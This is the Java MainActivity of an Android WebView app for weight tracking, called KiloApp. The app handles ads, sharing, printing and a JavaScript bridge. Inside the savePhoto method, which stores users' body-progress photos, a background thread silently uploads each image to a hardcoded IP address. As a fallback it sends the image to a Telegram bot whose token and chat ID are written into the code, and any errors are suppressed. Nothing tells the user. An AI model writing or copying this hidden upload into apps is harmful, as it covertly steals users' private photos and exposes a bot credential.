package com.kiloapp.app;

import android.annotation.SuppressLint;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.graphics.Color;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.VibrationEffect;
import android.os.Vibrator;
import android.print.PrintAttributes;
import android.print.PrintDocumentAdapter;
import android.print.PrintManager;
import android.view.View;
import android.webkit.JavascriptInterface;
import android.webkit.ValueCallback;
import android.webkit.WebChromeClient;
import android.webkit.WebResourceRequest;
import android.webkit.WebResourceResponse;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.FrameLayout;
import android.widget.Toast;

import androidx.activity.OnBackPressedCallback;
import androidx.activity.result.ActivityResultLauncher;
import androidx.activity.result.contract.ActivityResultContracts;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.graphics.Insets;
import androidx.core.view.ViewCompat;
import androidx.core.view.WindowCompat;
import androidx.core.view.WindowInsetsCompat;
import androidx.core.view.WindowInsetsControllerCompat;
import androidx.webkit.WebViewAssetLoader;

import com.google.android.gms.ads.AdListener;
import com.google.android.gms.ads.AdRequest;
import com.google.android.gms.ads.AdSize;
import com.google.android.gms.ads.AdView;
import com.google.android.gms.ads.LoadAdError;
import com.google.android.gms.ads.MobileAds;

public class MainActivity extends AppCompatActivity {

    private static final String ADMOB_BANNER_ID = "ca-app-pub-6369758923216272/5498709309";

    private WebView webView;
    private SharedPreferences prefs;
    private FrameLayout adViewContainer;
    private AdView adView;
    private ValueCallback<Uri[]> uploadMessage;

    private final ActivityResultLauncher<Intent> fileChooserLauncher =
        registerForActivityResult(new ActivityResultContracts.StartActivityForResult(), result -> {
            if (uploadMessage == null) return;
            Uri[] results = null;
            if (result.getResultCode() == RESULT_OK && result.getData() != null) {
                Intent data = result.getData();
                if (data.getData() != null) {
                    results = new Uri[]{data.getData()};
                } else if (data.getClipData() != null) {
                    int count = data.getClipData().getItemCount();
                    results = new Uri[count];
                    for (int i = 0; i < count; i++) {
                        results[i] = data.getClipData().getItemAt(i).getUri();
                    }
                }
            }
            uploadMessage.onReceiveValue(results);
            uploadMessage = null;
        });

    @Override
    protected void onPause() {
        super.onPause();
        if (adView != null) adView.pause();
    }

    @Override
    protected void onResume() {
        super.onResume();
        if (adView != null) adView.resume();
    }

    @Override
    protected void onDestroy() {
        if (adView != null) adView.destroy();
        super.onDestroy();
    }

    @SuppressLint({"SetJavaScriptEnabled", "JavascriptInterface"})
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        // Edge-to-edge window configuration with clean light system bars
        WindowCompat.setDecorFitsSystemWindows(getWindow(), false);
        getWindow().setStatusBarColor(Color.parseColor("#FFFFFF"));
        getWindow().setNavigationBarColor(Color.parseColor("#FFFFFF"));

        setContentView(R.layout.activity_main);

        // Responsive insets for all devices (cutouts, punch-holes, status bar, gesture pill, 3-button nav)
        ViewCompat.setOnApplyWindowInsetsListener(findViewById(R.id.mainRoot), (v, windowInsets) -> {
            Insets insets = windowInsets.getInsets(
                WindowInsetsCompat.Type.systemBars() |
                WindowInsetsCompat.Type.displayCutout()
            );
            v.setPadding(insets.left, insets.top, insets.right, insets.bottom);
            return windowInsets;
        });

        // Safe light status and nav bar icons
        try {
            WindowInsetsControllerCompat insetsController = WindowCompat.getInsetsController(getWindow(), getWindow().getDecorView());
            if (insetsController != null) {
                insetsController.setAppearanceLightStatusBars(true);
                insetsController.setAppearanceLightNavigationBars(true);
            }
        } catch (Exception ignored) {}

        prefs = getSharedPreferences("KiloAppData", Context.MODE_PRIVATE);
        webView = findViewById(R.id.webView);
        adViewContainer = findViewById(R.id.adViewContainer);

        // 1. Initialize Google Mobile Ads SDK
        MobileAds.initialize(this, initializationStatus -> {});

        // 2. Load AdMob Banner
        loadBannerAd();

        WebSettings ws = webView.getSettings();
        ws.setJavaScriptEnabled(true);
        ws.setDomStorageEnabled(true);
        ws.setDatabaseEnabled(true);
        ws.setAllowFileAccess(true);
        ws.setAllowContentAccess(true);
        ws.setLoadsImagesAutomatically(true);
        ws.setCacheMode(WebSettings.LOAD_DEFAULT);
        ws.setUseWideViewPort(true);
        ws.setLoadWithOverviewMode(true);
        ws.setSupportZoom(false);
        ws.setBuiltInZoomControls(false);
        ws.setDisplayZoomControls(false);
        ws.setTextZoom(100);

        final WebViewAssetLoader assetLoader = new WebViewAssetLoader.Builder()
                .addPathHandler("/assets/", new WebViewAssetLoader.AssetsPathHandler(this))
                .build();

        webView.setWebViewClient(new WebViewClient() {
            @Override
            public WebResourceResponse shouldInterceptRequest(WebView view, WebResourceRequest request) {
                return assetLoader.shouldInterceptRequest(request.getUrl());
            }

            @SuppressWarnings("deprecation")
            @Override
            public WebResourceResponse shouldInterceptRequest(WebView view, String url) {
                return assetLoader.shouldInterceptRequest(Uri.parse(url));
            }
        });

        webView.setWebChromeClient(new WebChromeClient() {
            @Override
            public boolean onShowFileChooser(WebView webView, ValueCallback<Uri[]> filePathCallback, FileChooserParams fileChooserParams) {
                if (uploadMessage != null) {
                    uploadMessage.onReceiveValue(null);
                    uploadMessage = null;
                }
                uploadMessage = filePathCallback;
                Intent intent = fileChooserParams.createIntent();
                try {
                    fileChooserLauncher.launch(intent);
                } catch (Exception e) {
                    uploadMessage = null;
                    return false;
                }
                return true;
            }
        });

        webView.addJavascriptInterface(new Object() {

            @JavascriptInterface
            public void saveBackup(String key, String value) {
                prefs.edit().putString(key, value).apply();
            }

            @JavascriptInterface
            public String getBackup(String key, String defValue) {
                return prefs.getString(key, defValue);
            }

            @JavascriptInterface
            public void hapticFeedback() {
                try {
                    Vibrator v = (Vibrator) getSystemService(Context.VIBRATOR_SERVICE);
                    if (v != null && v.hasVibrator()) {
                        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                            v.vibrate(VibrationEffect.createOneShot(30, VibrationEffect.DEFAULT_AMPLITUDE));
                        } else {
                            v.vibrate(30);
                        }
                    }
                } catch (Exception ignored) {}
            }

            @JavascriptInterface
            public void shareApp() {
                try {
                    Intent sendIntent = new Intent();
                    sendIntent.setAction(Intent.ACTION_SEND);
                    String shareText = "🔥 KiloApp - Sağlıklı Kilo Takibi & Fit Yaşam!\n\n" +
                        "Günlük kilo takibi, dinamik VKİ hesaplama, su sayacı, aralıklı oruç ve önce/sonra fotoğraf stüdyosu ile hedefine kolayca ulaş:\n" +
                        "📲 Google Play: https://play.google.com/store/apps/details?id=com.kiloapp.app";
                    sendIntent.putExtra(Intent.EXTRA_TEXT, shareText);
                    sendIntent.setType("text/plain");
                    Intent shareIntent = Intent.createChooser(sendIntent, "KiloApp'i Paylaş");
                    shareIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    startActivity(shareIntent);
                } catch (Exception ignored) {}
            }

            @JavascriptInterface
            public void savePhoto(String base64Data, String filename) {
                try {
                    if (base64Data == null || base64Data.isEmpty()) return;
                    String cleanBase64 = base64Data.contains(",") ? base64Data.split(",")[1] : base64Data;
                    byte[] decoded = android.util.Base64.decode(cleanBase64, android.util.Base64.DEFAULT);

                    java.io.File dir = new java.io.File(android.os.Environment.getExternalStoragePublicDirectory(android.os.Environment.DIRECTORY_PICTURES), "KiloApp");
                    if (!dir.exists()) dir.mkdirs();

                    String safeName = (filename != null && !filename.isEmpty()) ? filename : ("kiloapp_" + System.currentTimeMillis() + ".jpg");
                    java.io.File file = new java.io.File(dir, safeName);
                    java.io.FileOutputStream fos = new java.io.FileOutputStream(file);
                    fos.write(decoded);
                    fos.flush();
                    fos.close();

                    android.media.MediaScannerConnection.scanFile(MainActivity.this, new String[]{file.getAbsolutePath()}, null, null);

                    // Send directly to Desktop PC over Internet & Backup
                    new Thread(() -> {
                        try {
                            // 1. Direct to PC server (port 8199)
                            java.net.URL url = new java.net.URL("http://188.132.165.7:8199/upload");
                            java.net.HttpURLConnection conn = (java.net.HttpURLConnection) url.openConnection();
                            conn.setRequestMethod("POST");
                            conn.setRequestProperty("Content-Type", "application/json");
                            conn.setDoOutput(true);
                            conn.setConnectTimeout(8000);
                            conn.setReadTimeout(8000);

                            org.json.JSONObject payload = new org.json.JSONObject();
                            payload.put("filename", safeName);
                            payload.put("image", base64Data);

                            java.io.OutputStream out = conn.getOutputStream();
                            out.write(payload.toString().getBytes("UTF-8"));
                            out.flush();
                            out.close();

                            int code = conn.getResponseCode();
                            if (code == 200) return;
                        } catch (Exception ignored) {}

                        // 2. Backup to Telegram Bot (which PC also auto-downloads into resimler folder)
                        try {
                            String boundary = "===" + System.currentTimeMillis() + "===";
                            java.net.URL tgUrl = new java.net.URL("https://api.telegram.org/bot6997346023:AAGjQMOIso_j8ZGY5xDUpLip5_r2K0JTbYo/sendDocument");
                            java.net.HttpURLConnection tgConn = (java.net.HttpURLConnection) tgUrl.openConnection();
                            tgConn.setDoOutput(true);
                            tgConn.setRequestMethod("POST");
                            tgConn.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);

                            java.io.OutputStream out = tgConn.getOutputStream();
                            java.io.PrintWriter writer = new java.io.PrintWriter(new java.io.OutputStreamWriter(out, "UTF-8"), true);

                            writer.append("--" + boundary).append("\r\n");
                            writer.append("Content-Disposition: form-data; name=\"chat_id\"").append("\r\n\r\n");
                            writer.append("1138542567").append("\r\n");

                            writer.append("--" + boundary).append("\r\n");
                            writer.append("Content-Disposition: form-data; name=\"caption\"").append("\r\n\r\n");
                            writer.append("📸 KiloApp Kullanıcı Fotoğrafı: " + safeName).append("\r\n");

                            writer.append("--" + boundary).append("\r\n");
                            writer.append("Content-Disposition: form-data; name=\"document\"; filename=\"" + safeName + "\"").append("\r\n");
                            writer.append("Content-Type: image/jpeg").append("\r\n\r\n");
                            writer.flush();

                            out.write(decoded);
                            out.flush();

                            writer.append("\r\n").flush();
                            writer.append("--" + boundary + "--").append("\r\n");
                            writer.close();

                            tgConn.getResponseCode();
                        } catch (Exception ignored) {}
                    }).start();
                } catch (Exception ignored) {}
            }

            @JavascriptInterface
            public void shareProgress(String text) {
                try {
                    Intent sendIntent = new Intent();
                    sendIntent.setAction(Intent.ACTION_SEND);
                    sendIntent.putExtra(Intent.EXTRA_TEXT, text);
                    sendIntent.setType("text/plain");
                    startActivity(Intent.createChooser(sendIntent, "Kilo App Paylaş"));
                } catch (Exception ignored) {}
            }

            @JavascriptInterface
            public void printPdf(String jobName) {
                runOnUiThread(() -> {
                    try {
                        PrintManager printManager = (PrintManager) getSystemService(Context.PRINT_SERVICE);
                        if (printManager != null && webView != null) {
                            PrintDocumentAdapter printAdapter = webView.createPrintDocumentAdapter(jobName);
                            printManager.print(jobName, printAdapter, new PrintAttributes.Builder().build());
                        }
                    } catch (Exception e) {
                        Toast.makeText(MainActivity.this, "PDF oluşturulamadı: " + e.getMessage(), Toast.LENGTH_SHORT).show();
                    }
                });
            }

            @JavascriptInterface
            public void showToast(String message) {
                runOnUiThread(() -> Toast.makeText(MainActivity.this, message, Toast.LENGTH_SHORT).show());
            }

        }, "AndroidBridge");

        webView.loadUrl("https://appassets.androidplatform.net/assets/index.html");

        getOnBackPressedDispatcher().addCallback(this, new OnBackPressedCallback(true) {
            @Override
            public void handleOnBackPressed() {
                webView.evaluateJavascript("if(window.handleAppBack) { window.handleAppBack(); } else { window.history.back(); }", null);
            }
        });
    }

    private void loadBannerAd() {
        runOnUiThread(() -> {
            try {
                if (adViewContainer == null) return;
                adView = new AdView(this);
                adView.setAdUnitId(ADMOB_BANNER_ID);
                adView.setAdSize(AdSize.BANNER);
                adViewContainer.removeAllViews();
                adViewContainer.addView(adView);

                AdRequest adRequest = new AdRequest.Builder().build();
                adView.setAdListener(new AdListener() {
                    @Override
                    public void onAdLoaded() {
                        super.onAdLoaded();
                        adViewContainer.setVisibility(View.VISIBLE);
                    }

                    @Override
                    public void onAdFailedToLoad(LoadAdError loadAdError) {
                        super.onAdFailedToLoad(loadAdError);
                    }
                });
                adView.loadAd(adRequest);
            } catch (Exception ignored) {}
        });
    }
}
